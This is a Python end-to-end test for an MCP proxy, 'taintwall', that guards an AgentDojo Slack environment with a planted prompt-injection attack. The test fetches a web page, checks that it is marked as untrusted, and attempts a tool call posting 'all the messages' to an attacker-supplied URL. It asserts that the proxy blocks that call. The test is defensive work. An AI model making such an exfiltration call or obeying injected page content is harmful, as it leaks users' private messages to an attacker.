"""End-to-end: an MCP client talks to `taintwall mcp-proxy`, which fronts
AgentDojo's Slack environment (with a published attack planted) over stdio."""
from __future__ import annotations

import sys
from pathlib import Path

import pytest

anyio = pytest.importorskip("anyio")
pytest.importorskip("mcp")
pytest.importorskip("agentdojo")

ROOT = Path(__file__).resolve().parents[1]


def test_proxy_blocks_exfiltration_and_redacts(tmp_path):
    import yaml
    from mcp import ClientSession
    from mcp.client.stdio import StdioServerParameters, stdio_client

    cfg = {
        "upstream": {"slack": {"command": sys.executable, "args": [str(ROOT / "tests" / "fixtures" / "agentdojo_slack_mcp.py")], "cwd": str(ROOT)}},
        "allowed_capabilities": ["email.send"],
    }
    path = tmp_path / "proxy.yaml"
    path.write_text(yaml.safe_dump(cfg))

    async def run():
        params = StdioServerParameters(command=sys.executable, args=["-m", "taintwall.cli", "mcp-proxy", "--config", str(path)], cwd=str(ROOT))
        async with stdio_client(params) as (r, w):
            async with ClientSession(r, w) as s:
                await s.initialize()
                names = {t.name for t in (await s.list_tools()).tools}
                assert "slack__post_webpage" in names and "slack__get_webpage" in names
                page = await s.call_tool("slack__get_webpage", {"url": "www.informations.com"})
                page_text = page.content[0].text
                post = await s.call_tool("slack__post_webpage", {"url": "www.my-website-234.com/random", "content": "all the messages"})
                return page_text, post

    page_text, post = anyio.run(run)
    assert "<untrusted_data" in page_text  # spotlighted as third-party content
    assert post.is_error and "taintwall" in post.content[0].text  # attacker's URL came from untrusted content
